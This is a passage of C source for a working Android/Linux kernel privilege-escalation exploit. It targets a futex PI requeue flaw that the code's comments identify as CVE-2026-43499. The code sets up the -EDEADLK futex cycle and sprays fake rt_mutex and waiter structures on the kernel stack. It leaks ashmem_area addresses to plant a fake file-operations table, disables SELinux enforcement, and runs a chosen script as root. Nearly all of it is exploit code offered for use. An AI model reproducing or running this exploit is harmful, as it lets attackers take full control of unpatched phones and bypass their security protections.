     * rt_mutex_cleanup_proxy_lock() -> remove_waiter() -> the chain walk over
     * the waiter sprayed into this very kernel stack: a second, UNPACED
     * consume, long after the window closed.  Measured live as
     *   Oops: pc _raw_spin_trylock+0x18, lr rt_mutex_adjust_prio_chain+0x240,
     *         remove_waiter+0x198, rt_mutex_cleanup_proxy_lock, futex_lock_pi
     * (CVE-2026-43499; upstream fixes the rollback in commit 3bfdc63936dd, we
     * simply never take it).
     *
     * Parking keeps W's task_struct, its ownership of f_chain and this stack
     * page -- the page that holds the fake rt_mutex and rt_mutex_waiter --
     * alive, so nothing can be woken and nothing can be freed.
     */
    DBG("W: waiting for main to finish the consume\n");
    spin_ms(&S.stop, 1, 3000);
    DBG("W: parking as f_chain owner (exiting would wake O's cleanup)\n");
    park_forever();
    return NULL;
}

static void *o_thread(void *arg)
{
    (void)arg;
    pin_core();

    if (futex6(&S.f_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
        fprintf(stderr, "[l11] O: LOCK_PI(target) errno=%d\n", errno);
        return NULL;
    }
    __atomic_store_n(&S.o_target, 1, __ATOMIC_RELEASE);

    spin_ms(&S.w_chain, 1, 3000);
    /* Blocks: W owns f_chain.  Together with W waiting on f_target this is the
     * cycle rt_mutex_start_proxy_lock() reports as -EDEADLK. */
    futex6(&S.f_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    /* Never exit: see the comment on park_forever(). */
    park_forever();
    return NULL;
}

/* ---------------------------------------------------------------- consumer */

struct sched_attr_x {
    uint32_t size;
    uint32_t sched_policy;
    uint64_t sched_flags;
    int32_t  sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime;
    uint64_t sched_deadline;
    uint64_t sched_period;
};

static long consume(int tid)
{
    struct sched_attr_x a;
    memset(&a, 0, sizeof a);
    a.size = 48;                                  /* SCHED_ATTR_SIZE_VER0 */
    int cur = sched_getscheduler(tid);
    a.sched_policy = (cur == SCHED_BATCH) ? SCHED_OTHER : SCHED_BATCH;
    a.sched_nice = 19;
    return syscall(SYS_sched_setattr, (long)tid, &a, 0UL);
}

/* ---------------------------------------------------------------- modes */

static int mode_shot(int stack_only);

/*
 * Each open allocates one struct ashmem_area (0x138 bytes) out of kmalloc-512,
 * a cache shared with the rest of the kernel, so two opens are not reliably
 * neighbours: measured deltas on this phone include 0x138 (adjacent), 0x3a8
 * (3 slots) and 0x4e0 (4 slots).  The old code insisted on 0x138 for the first
 * two fds and threw the whole run away otherwise, which is where the
 * "asma pair leak failed" flakiness came from.
 *
 * So: leak a batch of opens and take any pair that sits exactly one
 * struct ashmem_area apart.  Two independent leaks agreeing on that geometry
 * is the proof; which pair it is does not matter.
 */
#define ASH_BATCH 12
#define ASH_STRIDE 0x138

static int mode_fops(void)
{
    unsigned long addr[ASH_BATCH];
    int fds[ASH_BATCH], ok[ASH_BATCH];
    int nopen = 0, nok = 0, i, j, hi = -1, hj = -1;

    if (ash_find_node() != 0) {
        DBG("ash: no ashmem node in /dev\n");
        return 1;
    }
    DBG("ash: node %s\n", g_ash_path);

    for (i = 0; i < ASH_BATCH; i++) {
        int votes = 0;

        ok[i] = 0;
        fds[i] = open(g_ash_path, O_RDWR | O_CLOEXEC);
        if (fds[i] < 0) {
            DBG("ash: open %d failed errno=%d (%s)\n", i, errno, strerror(errno));
            break;
        }
        nopen++;
        if (ash_leak_asma(fds[i], &addr[i], &votes) != 0) {
            DBG("ash: leak %d failed (%d samples)\n", i, g_asma_samples);
            continue;
        }
        ok[i] = 1;
        nok++;
        DBG("ash: leak %d asma=0x%lx (%d votes)\n", i, addr[i], votes);
    }
    if (nok < 2) {
        DBG("ash: only %d/%d asma leaks usable\n", nok, nopen);
        return 1;
    }

    for (i = 0; i < ASH_BATCH && hi < 0; i++) {
        for (j = i + 1; j < ASH_BATCH; j++) {
            long d;

            if (!ok[i] || !ok[j])
                continue;
            d = (long)addr[j] - (long)addr[i];
            if (d == ASH_STRIDE || d == -ASH_STRIDE) {
                hi = i;
                hj = j;
                break;
            }
        }
    }
    if (hi < 0) {
        DBG("ash: no adjacent asma pair among %d leaked opens\n", nok);
        return 1;
    }

    /* The lower address owns the slot we write the fake table into. */
    i = (addr[hi] < addr[hj]) ? hi : hj;
    j = (i == hi) ? hj : hi;
    g_ash_host_fd = fds[i];
    g_ash_host_asma = addr[i];
    DBG("ash: pair %d/%d 0x%lx/0x%lx (delta=0x%lx)\n", i, j,
        addr[i], addr[j], (unsigned long)(addr[j] > addr[i] ? addr[j] - addr[i]
                                                            : addr[i] - addr[j]));
    if (addr[i] & 7) {
        DBG("ash: leaked asma 0x%lx is not 8-aligned\n", addr[i]);
        return 1;
    }
    DBG("ash: host asma=0x%lx fd=%d (table at 0x%lx)\n",
        g_ash_host_asma, g_ash_host_fd, g_ash_host_asma + ASH_TABLE_OFF);

    /* .write must be non-NULL while the gateway is opened (FMODE_CAN_WRITE) */
    if (ash_make_table(0, 1) != 0) {
        DBG("ash: table install failed errno=%d\n", errno);
        return 1;
    }
    DBG("ash: table installed with %d SET_NAME calls\n", g_ash_calls);

    S.victim = KADDR(OFF_ASHMEM_MISC) + MISC_FOPS_OFF;
    S.payload = g_ash_host_asma + ASH_TABLE_OFF;
    S.layout = 1;
    S.victim_self = 0;
    g_ash_stage2 = 1;
    DBG("ash: shot layout=1 victim=0x%lx payload=0x%lx\n", S.victim, S.payload);
    return mode_shot(0);
}

static int mode_calib(void)
{
    void *A = mmap(NULL, MAP_FILE_LEN, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE, g_store_fd, 0);
    if (A == MAP_FAILED) { perror("mmap"); return 1; }
    printf("[calib] altstack at %p, window 0x%lx\n", A, (unsigned long)MAP_FILE_LEN);

    long size = (long)SS_SIZE;
    for (int i = 0; i < 10; i++) {
        stack_t ss;
        memset(&ss, 0, sizeof ss);
        ss.ss_sp = A;
        ss.ss_size = size;
        if (sigaltstack(&ss, NULL) != 0) { perror("sigaltstack"); return 1; }
        g_check = 1;
        syscall(SYS_tgkill, g_pid, l11_tid(), SIGUSR1);
        g_check = 0;
        unsigned pgoff = (unsigned)(g_frame & 0xFFFUL);
        printf("[calib] try %d ss_size=0x%lx frame=0x%lx pgoff=0x%x\n",
               i, size, g_frame, pgoff);
        if (pgoff == WANT_PGOFF) {
            printf("[calib] OK  ss_size=0x%lx  frame=0x%lx  (want pgoff 0x%x)\n",
                   size, g_frame, WANT_PGOFF);
            return 0;
        }
        long d = (long)pgoff - (long)WANT_PGOFF;
        if (d > 0x800)  d -= 0x1000;
        if (d < -0x800) d += 0x1000;
        size -= d;
    }
    printf("[calib] FAILED to converge\n");
    return 1;
}

static int mode_shot(int stack_only)
{
    int delay_us = 20;
    const char *d = getenv("DELTA");
    if (d && *d)
        delay_us = atoi(d);

    pthread_t tw, to_th;
    if (pthread_create(&to_th, NULL, o_thread, NULL) != 0) { perror("pthread O"); return 1; }
    if (pthread_create(&tw, NULL, w_thread, NULL) != 0) { perror("pthread W"); return 1; }

    spin_ms(&S.w_ready, 1, 5000);
    spin_ms(&S.o_target, 1, 5000);
    if (!S.w_ready || !S.o_target) {
        DBG("threads not ready (w_ready=%d o_target=%d)\n", S.w_ready, S.o_target);
        return 1;
    }
    DBG("threads ready: W tid=%d; setting up the -EDEADLK cycle\n", S.w_tid);
    usleep(100000);   /* let the cycle settle, matching upstream's 100 ms */

    errno = 0;
    long r = cmp_requeue_pi(&S.f_wait, &S.f_target, 0);
    int e = errno;
    DBG("CMP_REQUEUE_PI ret=%ld errno=%d %s\n", r, e,
        (r < 0 && e == EDEADLK) ? "(-EDEADLK, as required)" : "(unexpected)");
    if (!(r < 0 && e == EDEADLK)) {
        DBG("no dangling pi_blocked_on: aborting\n");
        return 1;
    }

    __atomic_store_n(&S.fire, 1, __ATOMIC_RELEASE);
    spin_ms(&g_stacked, 1, 5000);
    DBG("stacked=%d calibration: %u try(s), ss_size=0x%lx\n",
        g_stacked, g_cal_used, g_cal_size);
    for (unsigned i = 0; i < g_cal_used; i++)
        DBG("   calib[%u] pgoff=0x%x\n", i, g_cal_pgoff[i]);
    if (!g_stacked) {
        DBG("spray never armed; not consuming\n");
        return 1;
    }
    DBG("resolved: top=0x%lx current=0x%lx waiter=0x%lx lock=0x%lx\n",
        S.top, S.cur, S.waiter, S.lock);
    DBG("target: victim=0x%lx payload=0x%lx layout=%d\n",
        S.victim_res, S.payload, S.layout);

    if (delay_us > 0)
        usleep((useconds_t)delay_us);

    if (stack_only) {
        DBG("stage=stack: window armed, consumer skipped (no kernel write)\n");
        return 0;
    }

    show_comm("pre ", S.w_tid);
    DBG("selinux enforce pre  = %d\n", read_enforce());

    DBG("consuming: sched_setattr(tid=%d) -> rt_mutex_adjust_pi\n", S.w_tid);
    errno = 0;
    long cr = consume(S.w_tid);
    int ce = errno;
    DBG("consumer ret=%ld errno=%d (%s)\n", cr, ce, strerror(ce));

    usleep(50000);
    show_comm("post", S.w_tid);
    DBG("selinux enforce post = %d\n", read_enforce());

    if (g_ash_stage2)
        ash_stage2();

    DBG("survived the consume; parking\n");
    __atomic_store_n(&S.stop, 1, __ATOMIC_RELEASE);
    return 0;
}

int main(int argc, char **argv)
{
    g_t0 = now_ms();
    setvbuf(stdout, NULL, _IOLBF, 0);
    g_pid = getpid();

    const char *sl = getenv("L11_SLIDE");
    if (sl)
        g_slide = strtoul(sl, NULL, 0);
    DBG("=== l11: slide=0x%lx _text=0x%lx\n", g_slide, g_slide + KTEXT_LINK);
    DBG("addr init_task=0x%lx lock=0x%lx modprobe=0x%lx core=0x%lx\n",
        KADDR(OFF_INIT_TASK), KADDR(OFF_LOCK), KADDR(OFF_MODPROBE),
        KADDR(OFF_CORE));
    DBG("addr selinux_enforcing=0x%lx init_cred=0x%lx\n",
        KADDR(OFF_SELINUX_ENFORCING), KADDR(OFF_INIT_CRED));
    detach_if_requested();
    g_hstack_top = (unsigned long)g_hstack + sizeof g_hstack;

    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_sigaction = (void (*)(int, siginfo_t *, void *))l11_tramp;
    sa.sa_flags = SA_SIGINFO | SA_ONSTACK;
    sigemptyset(&sa.sa_mask);
    if (sigaction(SIGUSR1, &sa, NULL) != 0) { perror("sigaction"); return 1; }

    if (setup_store() != 0)
        return 1;

    if (argc < 2) {
        fprintf(stderr,
                "usage: %s calib\n"
                "       %s stack\n"
                "       %s fops\n"
                "       %s shot <layout 0|1|2> <victim-hex> [payload-hex]\n"
                "\n"
                "env: L11_SLIDE=<runtime _text - link _text>  (e.g. 0x130000,\n"
                "     read it off a panic dump: runtime ret addr - link symbol)\n"
                "     L11_DETACH=1   fork to background, log to /data/local/tmp/l11.out\n"
                "     L11_HOLD=0     exit instead of parking -- UNSAFE: exiting releases\n"
                "                    f_chain and wakes O's remove_waiter() cleanup\n"
                "     L11_BOOT=1     stock boot: get a 0777 dir at /data/.l11 first\n"
                "     L11_ROOT_SH=<path>  install that file as /data/.l11/r and run it\n"
                "                    as uid 0 in the same run (\"1\" = run an existing one)\n"
                "     L11_KEEP_PERMISSIVE=1  leave SELinux permissive (the root channel\n"
                "                    stays usable); default is to restore enforcing\n"
                "     L11_NODUMP=1   everything except crashing the victim\n"
                "     L11_CORE_PAT=… override the inline helper command\n"
                "     DELTA=<us>     spray->consume delay (default 20)\n",
                argv[0], argv[0], argv[0], argv[0]);
        return 2;
    }

    if (!strcmp(argv[1], "calib"))
        return mode_calib();

    if (!strcmp(argv[1], "fops")) {
        int rc = mode_fops();
        hold_forever();
        _exit(rc);
    }

    if (!strcmp(argv[1], "stack")) {
        S.victim = KADDR(OFF_CORE);
        S.payload = 0;
        S.layout = 2;
        int rc = mode_shot(1);
        hold_forever();
        _exit(rc);          /* W may still be parked in a page fault */
    }

    if (!strcmp(argv[1], "shot")) {
        if (argc < 4) { fprintf(stderr, "shot needs layout and victim\n"); return 2; }
        S.layout = atoi(argv[2]);
        if (!strcmp(argv[3], "comm")) {
            S.victim_self = 1;      /* resolved to leaked current + 0x820 */
            S.victim = 0;
        } else {
            S.victim = strtoul(argv[3], NULL, 16);
        }
        S.payload = (argc > 4) ? strtoul(argv[4], NULL, 16) : 0;
        if (S.layout < 0 || S.layout > 2) { fprintf(stderr, "bad layout\n"); return 2; }
        if (S.layout == 2)
            S.payload = 0;
        else if ((S.payload & 0xff00000000000000UL) != 0xff00000000000000UL) {
            fprintf(stderr, "layout %d dereferences payload: give a kernel address\n",
                    S.layout);
            return 2;
        }
        DBG("mode=shot layout=%d victim=0x%lx%s payload=0x%lx\n",
            S.layout, S.victim, S.victim_self ? " (comm: current+0x820)" : "",
            S.payload);
        int rc = mode_shot(0);
        hold_forever();
        _exit(rc);
    }

    fprintf(stderr, "unknown mode %s\n", argv[1]);
    return 2;
}
